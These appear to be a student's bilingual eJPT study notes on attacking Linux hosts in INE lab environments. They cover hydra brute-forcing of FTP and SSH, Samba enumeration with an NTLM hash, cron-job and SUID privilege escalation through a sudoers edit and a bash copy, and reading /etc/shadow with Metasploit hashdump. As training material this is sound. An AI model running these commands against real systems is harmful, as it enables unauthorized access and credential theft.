# eJPT - Course 5: System/Host Based Attacks (Linux)

#eJPT #linux #privilege-escalation #exploitation #pentest

---

## 📌 Overview

```
Course 5 - Linux Topics:
├── Exploiting FTP
├── Exploiting SSH
├── Exploiting Samba
├── Linux Privilege Escalation
│   ├── Kernel Exploits
│   ├── Misconfigured Cron Jobs
│   └── SUID Binaries
└── Dumping Linux Password Hashes
```

---

## 📁 Exploiting FTP (Port 21)

### طريقتين للاستغلال

| الطريقة | الوصف |
|---------|-------|
| **PoC على version قديمة** | ابحث عن exploit للـ version بـ searchsploit |
| **Brute-force** | استخدم hydra للحصول على credentials |

### الطريقة 1: Brute-force بـ Hydra
```bash
# Nmap scan الأول
nmap -sS -sC -sV -p- -O -T4 demo.ine.local

# Brute-force
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users \
      -P /usr/share/metasploit-framework/data/wordlists/unix_passwords \
      demo.ine.local -t 4 ftp
```

### الطريقة 2: PoC على Version قديمة
```bash
# كشف الـ version
nmap -sV -p21 demo.ine.local

# البحث عن exploit
searchsploit ProFTPd
```

### الاتصال بـ FTP
```bash
ftp demo.ine.local
```

---

## 🔐 Exploiting SSH (Port 22)

### نوعين للـ Authentication

| النوع | الوصف |
|-------|-------|
| **Username & Password** | الأكثر شيوعاً |
| **Key-based** | يعتمد على `id_rsa` key |

### الطريقة 1: Brute-force بـ Hydra
```bash
# Nmap scan الأول
nmap -sS -sC -sV -p- -O -T4 demo.ine.local

# Brute-force
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users \
      -P /usr/share/metasploit-framework/data/wordlists/unix_passwords \
      demo.ine.local -t 4 ssh
```

### الطريقة 2: PoC على Version قديمة
```bash
# كشف الـ version
nmap -sV -p22 demo.ine.local

# البحث عن exploit
searchsploit OpenSSH 7.1
```

### الاتصال بـ SSH
```bash
ssh admin@demo.ine.local
whoami        # التحقق من المستخدم
groups        # التحقق من الـ groups
```

---

## 🖥️ Exploiting Samba (Port 445)

### الخطوة 1: Enumeration بـ smbmap
```bash
# مع credentials
smbmap -H 192.56.47.3 -u admin -p password1

# مع NTLM Hash بدون password
smbmap -u nancy -p 'aad3b435b51404eeaad3b435b51404ee:b3ddea4b4b957f3e037af75cfe5317ad' \
       -H target.ine.local
```

### الخطوة 2: الوصول للـ Shares بـ smbclient
```bash
smbclient //target.ine.local/HRDocuments -U tom
```

### الخطوة 3: Enumeration بـ enum4linux
```bash
# بدون credentials
enum4linux -a 192.56.47.3

# مع credentials
enum4linux -a 192.56.47.3 -u admin -p password1
```

---

## ⬆️ Linux Privilege Escalation

### 1️⃣ Kernel Exploits

**الأداة:** Linux Exploit Suggester
```
https://github.com/The-Z-Labs/linux-exploit-suggester
```

```bash
# 1. رفع الأداة على الـ target (عبر meterpreter)
upload les.sh

# 2. جعل الـ script قابل للتشغيل
chmod +x les.sh

# 3. تشغيل الـ script
./les.sh
```

> [!tip] اختار الـ CVE الأول في القائمة لأنه الأعلى احتمالاً للنجاح

> [!warning] في Linux Kernel Exploits، **لازم تقرأ الـ script والـ CVE** كويس عشان تعرف تستغله صح

---

### 2️⃣ Misconfigured Cron Jobs

```bash
# فحص الـ group للمستخدم
groups student

# عرض الـ cron jobs الشغالة
crontab -l

# البحث عن الـ script اللي بيشغل الـ cron job
grep -rnw /usr -e "/home/student/message"
grep -nri "/tmp/message" /usr
# غيّر /usr بأي path تاني لو محتاج
```

#### السيناريو:
```
- لقينا script اسمها copy.sh بتشتغل كـ root في cron job
- المستخدم student عنده write permission على copy.sh
- نقدر نعيد كتابة الـ script عشان نعمل privesc
```

```bash
# إعادة كتابة الـ script (بدون vim/nano)
printf '#! /bin/bash\necho "student ALL=NOPASSWD:ALL" >> /etc/sudoers' \
> /usr/local/share/copy.sh

# بعد ما الـ cron job يشتغل، هتبقى student sudo بدون password
sudo su
```

---

### 3️⃣ SUID Binaries

```bash
# فحص نوع الملف
file welcome

# قراءة محتوى الـ binary
strings welcome
```

#### السيناريو:
```
- عندنا ملفين binary: welcome و greetings
- welcome عنده SUID permissions (بيشتغل كـ root)
- welcome بيستدعي greetings جواه
- نقدر نعيد كتابة greetings عشان يعطينا root shell
```

```bash
# استبدال greetings بـ bash copy
cp /bin/bash greetings

# تشغيل welcome (هيشتغل كـ root ويعطيك bash)
./welcome
```

---

## 🔑 Dumping Linux Password Hashes

### مواقع الـ Passwords في Linux

| الملف | المحتوى | الصلاحيات |
|-------|---------|-----------|
| `/etc/passwd` | معلومات المستخدمين | قابل للقراءة من أي user |
| `/etc/shadow` | الـ hashes المشفرة | root فقط |

### الخطوات:

```bash
# 1. Nmap scan
nmap -sS -sC -sV -p- -O -T4 demo.ine.local

# 2. بعد الـ exploitation، اقرأ الـ shadow file
cat /etc/shadow

# 3. Dump الـ hashes بـ Metasploit
use post/linux/gather/hashdump
show options
set SESSION <session_id>
run

# 4. Crack الـ hashes
use auxiliary/analyze/crack_linux
# مهم: حدد نوع الـ hash الصح وset it to true
run
```

---

## 🗂️ Quick Reference - أهم الأدوات

| الهجوم | الأداة |
|--------|--------|
| FTP/SSH Brute-force | `hydra` |
| SMB Enumeration | `smbmap` + `enum4linux` |
| SMB Access | `smbclient` |
| Kernel Exploits | `linux-exploit-suggester` |
| Hash Dumping | `post/linux/gather/hashdump` |
| Hash Cracking | `auxiliary/analyze/crack_linux` |
| PoC Search | `searchsploit` |

---

## 🔗 Related Notes

- [[eJPT - Course 5 - Windows Attacks]]
- [[eJPT - Course 4 - Vulnerability Assessment]]
- [[eJPT - Course 3 - Enumeration]]
- [[Linux Privilege Escalation Techniques]]

---

*Last Updated: 2025 | Source: eJPT Course 5 Notes - Linux Section*
